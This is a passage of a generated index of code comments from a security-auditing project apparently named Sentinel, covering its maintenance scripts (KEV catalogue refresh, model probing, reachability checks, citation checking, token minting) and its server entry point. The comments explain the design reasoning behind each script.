 * Phase 11 Step 2. Does corroboration between detectors actually predict truth?
 * Buckets every finding by whether an independent detector agreed with it, and
 * prints how often each bucket is real. The ship rule (docs/CORROBORATION.md
 * sec 6) is stated in the instrument: a tier's multiplier is earned only when
 * its corroborated findings are measurably more real than the uncorroborated
 * baseline. Without a model run there is usually nothing to corroborate, and it
 * says so rather than inventing a lift.
 */
```

**Line 539** 

```
/**
 * The host detector (3.17) has its own corpus, because its input is a machine's
 * configuration rather than a source file. Deterministic and free, like the
 * secret scanner, so it always runs. Prints the measured precision, the Wilson
 * interval, and whether DETECTOR_EVIDENCE.host is still in step with it.
 */
```

## scripts/kev.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  npm run kev - refresh the CISA Known Exploited Vulnerabilities snapshot
 * ===========================================================================
 *
 *  WHY REFRESHING IS A COMMAND AND NOT A CRON JOB
 *    Updating the catalogue changes what the product reports, so it should
 *    produce a diff somebody can look at, land in a commit, and be named in
 *    an evaluation. A background refresh would make the same corpus score
 *    differently on Tuesday than Monday with nothing in the history saying
 *    why.
 *
 *    That is the same argument rules/corpus.json makes for being a file.
 *
 *  WHAT IT WRITES
 *    data/kev.json, CISA's document as published. Deliberately not reshaped
 *    into this project's own format: keeping the upstream shape means the
 *    file can be diffed against a fresh download, and a field this code does
 *    not read yet is still there when it does. 03-detect/kev.ts does the
 *    interpreting.
 *
 *  USAGE
 *    npm run kev
 *    npm run kev -- --check      report staleness without downloading
 *
 *  EDIT THIS FILE WHEN
 *    - CISA moves the feed (KEV_URL below)
 */
```

**Line 36** 

```
/** Old enough that the signal is worth doubting. CISA adds entries weekly. */
```

**Line 95** 

```
// VALIDATE BEFORE OVERWRITING. A captive-portal login page or an error
```

**Line 96** 

```
// document returns 200 with HTML in it, and writing that over a good
```

**Line 97** 

```
// snapshot would turn a working signal off while looking like a success.
```

**Line 130** 

```
// What CHANGED is the interesting part, and it is what makes this worth
```

**Line 131** 

```
// being a commit: newly exploited vulnerabilities are the reason to look.
```

## scripts/migrate.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  npm run migrate - apply pending database migrations
 * ===========================================================================
 *
 *  USAGE
 *    npm run migrate          apply everything not yet applied
 *    npm run migrate -- --dry show what would run, change nothing
 *
 *  WHY A --dry FLAG EXISTS
 *    Because the answer to "what is about to happen to production" should be
 *    obtainable without finding out.
 */
```

## scripts/model.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * Cost and profit sandbox: `npm run model -- [flags]`
 *
 * Every number in docs/COST-MODEL.md comes from this script, so the doc and
 * the model cannot drift. Change an assumption on the command line and see the
 * whole P&L move - the point is to interrogate the assumptions, not to trust
 * a table someone else computed.
 *
 *   npm run model                                  # defaults: 30 users
 *   npm run model -- --users 5000 --price 10
 *   npm run model -- --users 5000 --conversion 0.05 --price 20
 *   npm run model -- --audits 20 --chars 100000 --cap 16000
 *   npm run model -- --model qwen-plus --dedup 0
 */
```

**Line 17** 

```
// Alibaba Model Studio, International (Singapore).
```

**Line 34** 

```
// per user per month
```

**Line 36** 

```
// AUDIT_MAX_TOKENS
```

**Line 38** 

```
// dedup needs volume to pay off
```

**Line 39** 

```
// realistic report length
```

**Line 41** 

```
// 1 = everyone pays
```

**Line 58** 

```
/**
 * Infrastructure is a step function, not a curve. A single small instance
 * carries a demo; past a few hundred users you need shared state, workers, and
 * somewhere to put logs - and that step is most of the bill at every scale.
 */
```

## scripts/models.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  npm run models - ask the provider what it will actually serve you
 * ===========================================================================
 *
 *  WHY THIS EXISTS
 *    "Is DeepSeek enabled on my account?" is a question about somebody's
 *    console, and consoles get redesigned. Describing a menu path is advice
 *    that goes stale and cannot be checked.
 *
 *    The provider already knows the answer. OpenAI-compatible endpoints
 *    expose GET /models, which returns exactly what this key may call - so
 *    this asks, rather than guessing.
 *
 *    It also answers the question one step later, which is the one that
 *    actually costs money: of the models you CAN call, which ones does this
 *    codebase know the price of? An untabulated model is charged at
 *    FALLBACK_RATE, the most expensive in the table, so a budget drains
 *    several times faster than the money does.
 *
 *  IT COSTS NOTHING. Listing models is not an inference call.
 *
 *  USAGE
 *    npm run models              every model the key can reach
 *    npm run models -- --grep deepseek
 *
 *  EDIT THIS FILE WHEN
 *    - a provider exposes its catalogue somewhere other than /models
 */
```

**Line 43** 

```
// qwenBaseUrl(), NOT process.env.QWEN_BASE_URL.
```

**Line 44** 

```
//
```

**Line 45** 

```
//   A BLANK QWEN_BASE_URL IS CORRECT AND MEANS "the default endpoint" -
```

**Line 46** 

```
//   that is what .env.example tells people to leave it as. Reading the raw
```

**Line 47** 

```
//   variable saw an empty string and refused to run, telling the user to
```

**Line 48** 

```
//   set something that was already right.
```

**Line 49** 

```
//
```

**Line 50** 

```
//   The config layer exists to resolve exactly this, and going around it
```

**Line 51** 

```
//   reimplemented the question badly. Anything that needs a setting should
```

**Line 52** 

```
//   ask 01-config for it rather than read process.env directly.
```

**Line 80** 

```
// The provider's own words. A 401 here means the key, a 403 usually means
```

**Line 81** 

```
// billing, and guessing between them wastes an afternoon.
```

## scripts/probe-tools.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  npm run probe - find out WHICH request shape a model will accept
 * ===========================================================================
 *
 *  WHY THIS EXISTS
 *    deepseek-v4 refuses a forced tool call with this, and the wording is
 *    the whole clue:
 *
 *      <400> InternalError.Algo.InvalidParameter: The tool_choice parameter
 *      does not support being set to required or object IN THINKING MODE
 *
 *    That is not "this model has no tools". It is "these two features are
 *    mutually exclusive on this gateway". The model has tools; it has
 *    thinking mode on; and the gateway will not let a forced tool_choice sit
 *    beside it. Reading the sentence carefully turns a dead end into a
 *    question with three candidate answers.
 *
 *    NO_FORCED_TOOL_CALL in 06-ai/audit.ts currently answers it by giving
 *    up: deepseek skips the tool path and goes straight to JSON mode. That
 *    is correct and cheap - it stopped paying for a call guaranteed to fail
 *    - but it is a workaround, and it costs the provider-enforced schema.
 *    The measured price of losing that schema was 5 of 100 files returning
 *    output that would not parse.
 *
 *    So: is the schema recoverable? This asks the provider rather than
 *    guessing, in four requests costing a fraction of a cent.
 *
 *  WHY IT IS A SCRIPT AND NOT A UNIT TEST
 *    The answer lives on the vendor's side and changes when they change it.
 *    A test would either mock the gateway - proving nothing about the real
 *    one - or need a paid key in CI. This is a thing you run when a model
 *    changes, like `npm run models`, and it prints what to do next.
 *
 *  USAGE
 *    npm run probe                      the configured AUDIT_MODEL
 *    npm run probe -- --model qwen-plus
 *
 *  EDIT THIS FILE WHEN
 *    - a provider adds another way to switch reasoning off (add a shape)
 */
```

**Line 56** 

```
/** Small on purpose. This measures whether a request is ACCEPTED, not quality. */
```

**Line 71** 

```
/** What it would mean if this one worked. */
```

**Line 74** 

```
/** Overrides the default system prompt, where the shape needs a specific one. */
```

**Line 96** 

```
// A DashScope extension to the OpenAI-compatible body, not part of the
```

**Line 97** 

```
// OpenAI API, which is why it is cast past the SDK's types rather than
```

**Line 98** 

```
// added to them.
```

**Line 118** 

```
// THE FIRST VERSION OF THIS SHAPE FAILED, AND THE PROBE WAS WRONG, NOT
```

**Line 119** 

```
// THE SERVER.
```

**Line 120** 

```
//
```

**Line 121** 

```
//   <400> 'messages' must contain the word 'json' in some form, to use
```

**Line 122** 

```
//   'response_format' of type 'json_object'
```

**Line 123** 

```
//
```

**Line 124** 

```
//   That looked like a live bug in the audit path until the actual
```

**Line 125** 

```
//   request was checked: jsonMode() appends JSON_MODE_INSTRUCTION, which
```

**Line 126** 

```
//   says "Return ONLY a single JSON object", so production has always
```

**Line 127** 

```
//   satisfied the rule. The probe used a shorter system prompt and
```

**Line 128** 

```
//   tripped a requirement production never meets.
```

**Line 129** 

```
//
```

**Line 130** 

```
//   A control that does not send what production sends is not a control.
```

**Line 131** 

```
//   It nearly produced a confident report of a bug that did not exist,
```

**Line 132** 

```
//   which would have been worse than finding nothing.
```

**Line 173** 

```
// ACCEPTED IS NOT THE SAME AS OBEYED, and conflating them is how a
```

**Line 174** 

```
// gateway that quietly ignores tool_choice gets mistaken for one that
```

**Line 175** 

```
// honours it. A shape only counts if the reply came back in it.
```

**Line 196** 

```
// The provider's own sentence, not a paraphrase. The wording is what
```

**Line 197** 

```
// told us thinking mode was the conflict in the first place.
```

## scripts/reach.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  npm run reach - can this machine actually talk to the other one?
 * ===========================================================================
 *
 *  WHY THIS EXISTS
 *    Connecting a second machine fails in four places, and from the client
 *    they all look identical: a request that does not come back.
 *
 *      1. nothing is listening        the server is not running
 *      2. bound to loopback only      running, and only to itself (HOST)
 *      3. a firewall                  reachable by the host, not by you
 *      4. the token                   reachable, authenticated, refused
 *
 *    Each has a different fix and guessing between them wastes an evening.
 *    This walks them in order and stops at the first that fails, so the
 *    output names one thing to do rather than a list of possibilities.
 *
 *  USAGE
 *    npm run reach                          uses SENTINEL_API_URL from .env
 *    npm run reach -- --url http://kali.local:3000
 *
 *  EDIT THIS FILE WHEN
 *    - a new failure mode turns out to be common enough to name
 */
```

**Line 39** 

```
/** A TCP connect, which distinguishes "nothing listening" from "no answer". */
```

**Line 49** 

```
// ECONNREFUSED means something answered "no" - the host is up and nothing
```

**Line 50** 

```
// is on that port. A TIMEOUT usually means a firewall dropped it silently,
```

**Line 51** 

```
// which is a different fix, so the two are reported differently.
```

**Line 71** 

```
// --- 1 and 2: is anything listening, and is it listening to US ----------
```

**Line 114** 

```
// --- 3: is it Sentinel, and is it healthy -------------------------------
```

**Line 132** 

```
// --- 4: the token -------------------------------------------------------
```

## scripts/references.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  npm run refs - check that every citation still resolves
 * ===========================================================================
 *
 *  WHY A CITATION NEEDS CHECKING AND A COMMENT DOES NOT
 *    A dead link is worse than no link. It still LOOKS like diligence, so a
 *    reader stops there rather than going to find the real source, and the
 *    remediation advice quietly reverts to being unsourced while appearing
 *    more credible than ever.
 *
 *    Documentation gets reorganised. The OWASP Cheat Sheet Series renames
 *    sheets, NIST republishes revisions at new paths, and nothing tells the
 *    projects citing them. So the references in rules/corpus.json are
 *    treated as an external dependency that rots, which is what they are.
 *
 *  WHY IT IS A SCRIPT AND NOT A TEST
 *    The same reason `npm run probe` is. It needs the network, so as a test
 *    it would either be skipped in CI or make the suite fail on a train.
 *    The unit test beside the corpus checks the things that CAN be checked
 *    offline - that every rule HAS a reference, that the URL is https, that
 *    the host is one of the allowed authorities - and this checks the one
 *    thing that needs the internet.
 *
 *  USAGE
 *    npm run refs
 *    npm run refs -- --cwe      also check the derived CWE pages
 *
 *  EDIT THIS FILE WHEN
 *    - an authority starts refusing HEAD requests (add it to GET_ONLY)
 */
```

**Line 35** 

```
/** Hosts that answer HEAD with an error but serve GET fine. */
```

**Line 48** 

```
// A HEAD that is refused as a method rather than as a URL says nothing
```

**Line 49** 

```
// about whether the page exists, so ask again properly.
```

**Line 63** 

```
// Deduplicated: several rules share the Transport Layer Security sheet,
```

**Line 64** 

```
// and checking it once is enough. The rules that cite it are all reported
```

**Line 65** 

```
// together so a failure names everything it breaks.
```

**Line 85** 

```
// Sequential on purpose. This is twenty-odd requests against a handful of
```

**Line 86** 

```
// volunteer-run documentation sites; there is nothing to gain by opening
```

**Line 87** 

```
// them all at once and it is rude.
```

## scripts/resume.ts

[Back to top](#table-of-contents)

**Line 1** (kept in code)

```
/**
 * ===========================================================================
 *  RESUME - where the unfinished work is
 * ===========================================================================
 *
 *  THE PROBLEM THIS SOLVES
 *    Every parked decision, blocked measurement and accepted limitation in
 *    this project lived in documentation and in somebody's memory. The code
 *    said nothing. Open src/lib/risk.ts cold and there is no sign that the
 *    model constant is a placeholder waiting on a measurement, or that
 *    changing it moves the ranking.
 *
 *    54 of 99 source files carry an "EDIT THIS FILE WHEN" note, which says
 *    what would make you edit the file. None of them said what was left
 *    undone in it. Those are different questions and the second is the one
 *    you need after a month away.
 *
 *  WHY THE INDEX IS GENERATED AND NOT WRITTEN
 *    A hand-kept list of outstanding work is wrong within a fortnight: the
 *    code moves and the list does not. So the markers live in the source,
 *    beside the thing they describe, and docs/RESUME.md is produced FROM
 *    them. There is one copy of the truth and it sits where the work is.
 *
 *    resume.test.ts then fails if the committed index does not match what
 *    the markers currently say, which is the same guard loadCorpus() uses
 *    when a corpus file has no label: a silent disagreement between two
 *    files is worse than an error.
 *
 *  THE FORMAT
 *      RESUME(some-id) BLOCKED
 *        Prose, indented, until the comment block ends.
 *
 *    Three states, and the distinction is who has to act:
 *
 *      BLOCKED   cannot proceed here without something external - a key, a
 *                provider, a decision from somebody else.
 *      PARKED    deliberately not built. The reasoning is written down and
 *                the work is real, but it was scoped out on purpose.
 *      KNOWN     an accepted limitation that is not going to be fixed now,
 *                and is deliberately left visible rather than hidden.
 *
 *    A thing that is merely not done yet gets no marker. This file is for
 *    work somebody decided about, not for a backlog.
 *
 *  USAGE
 *      npm run resume            print the outstanding work
 *      npm run resume -- --write regenerate docs/RESUME.md
 *
 *  EDIT THIS FILE WHEN
 *    - a new marker state is needed (add it to STATES, and say what it means)
 */
```

**Line 60** 

```
/** Ordered by how much they should worry a reader. */
```

**Line 67** 

```
/** Directories whose contents are not ours to annotate. */
```

**Line 80** 

```
/**
 * Strip whatever comment syntax the file uses.
 *
 * The markers live in four different comment styles across .ts, .sql and
 * .md, and the parser should not care which. Leading punctuation goes; the
 * relative indentation that shapes the prose stays.
 */
```

**Line 99** 

```
// INDENTATION IS WHAT ENDS THE BLOCK, and the first parser got this
```

**Line 100** 

```
// wrong. It tried to stop at the next all-caps heading, which never
```

**Line 101** 

```
// matched because decommenting leaves a leading space - so every marker
```

**Line 102** 

```
// swallowed the rest of its file's documentation and docs/RESUME.md came
```

**Line 103** 

```
// out four times the length of the actual outstanding work.
```

**Line 104** 

```
//
```

**Line 105** 

```
// The convention is that a marker's prose is indented under its header,
```

**Line 106** 

```
// exactly as the surrounding files already write their own sections. So
```

**Line 107** 

```
// the body is every following line indented FURTHER than the header, and
```

**Line 108** 

```
// the first line back at the header's own indent ends it. That needs no
```

**Line 109** 

```
// list of heading shapes to keep up to date.
```

**Line 116** 

```
// The end of the comment, or code, ends the marker either way.
```

**Line 117** 

```
//.test(raw)) break;
```

**Line 123** 

```
// A blank line is kept only if the prose continues under it, so a
```

**Line 124** 

```
// marker does not end up with the gap before the next section.
```

**Line 153** 

```
/** Remove the shared leading indent, so the index reads as prose. */
```

**Line 183** 

```
/** Every marker in the project, worst state first, then by file. */
```

**Line 191** 

```
// This file defines the format, so its own examples are not markers.
```

**Line 283** 

```
// Only when run directly, so the test can import collect() and render().
```

## scripts/token.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  npm run token - mint, list and revoke service tokens
 * ===========================================================================
 *
 *  USAGE
 *    npm run token -- --list
 *    npm run token -- --mint --label "claude desktop" --scopes audit:run,audit:read
 *    npm run token -- --mint --label "ci" --scopes audit:run --days 90
 *    npm run token -- --revoke 3
 *
 *  WHY MINTING IS A CLI COMMAND AND NOT AN API ENDPOINT
 *    An endpoint that issues credentials is a credential-issuing endpoint,
 *    and it has to be protected by something. Whatever that something is
 *    becomes the real key to the system, so the endpoint has not removed the
 *    problem, only moved it somewhere less visible.
 *
 *    Requiring shell access on the host means the person minting a token
 *    already has the machine. There is nothing left to escalate to.
 *
 *  THE TOKEN IS PRINTED ONCE
 *    Only its digest is stored, so this is genuinely the only time it can be
 *    read. Lose it and mint another - there is no recovery path, by design.
 */
```

**Line 57** 

```
/** The operator this token belongs to, from ALLOWED_OPERATORS. */
```

## server.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  SENTINEL - server entry point
 * ===========================================================================
 *
 *  This file is deliberately tiny. It does two things: build the app, and
 *  listen. Everything else lives under src/server/, numbered so the directory
 *  listing is the table of contents.
 *
 *      1  config          settings, limits, model names and prices
 *      2  observability   the SIEM event log
 *      3  security        reputation, SSRF, allowlists, honeypots, breaker
 *      4  http            request identity, guards, rate limit, headers, CORS
 *      5  auth            who you are (Supabase) and what you may do
 *      6  ai              model ladder, budgets, error classification, audit
 *      7  routes          one file per endpoint
 *      8  app             assembly, banner, listen, shutdown
 *
 *  START HERE:  src/server/README.md  is the map - which file owns what, and
 *  which one to open for a given change.
 *
 *  Validation is called explicitly below rather than happening when a module
 *  is imported. Importing a file should not be able to kill the process - see
 *  the header of 01-config/env.ts for the bug that taught us that.
 */
```

**Line 38** 

```
// The interactive operator shell WebSocket (8.5). A no-op unless
```

**Line 39** 

```
// OPERATOR_SHELL_ENABLED, and it authenticates every upgrade as an operator,
```

**Line 40** 

```
// so an instance that never sets the flag exposes nothing.
```

**Line 43** 

```
// Start the syslog receiver if it was deliberately enabled. Like the audit
```

**Line 44** 

```
// worker, a failure here must not stop the web server: the HTTP ingest
```

**Line 45** 

```
// endpoint and everything else keep working, and only network syslog is
```

**Line 46** 

```
// affected. It is off unless SYSLOG_ENABLED=true, so this is usually a
```

**Line 47** 

```
// no-op. See 3.25.
```

**Line 55** 

```
// Registered here rather than inside listen(), because this is the only
```

**Line 56** 

```
// place that owns the process. A library function that installs signal
```

**Line 57** 

```
// handlers as a side effect is a library function that cannot be used
```

**Line 58** 

```
// twice, and the test suite creates servers. See 8.4.
```

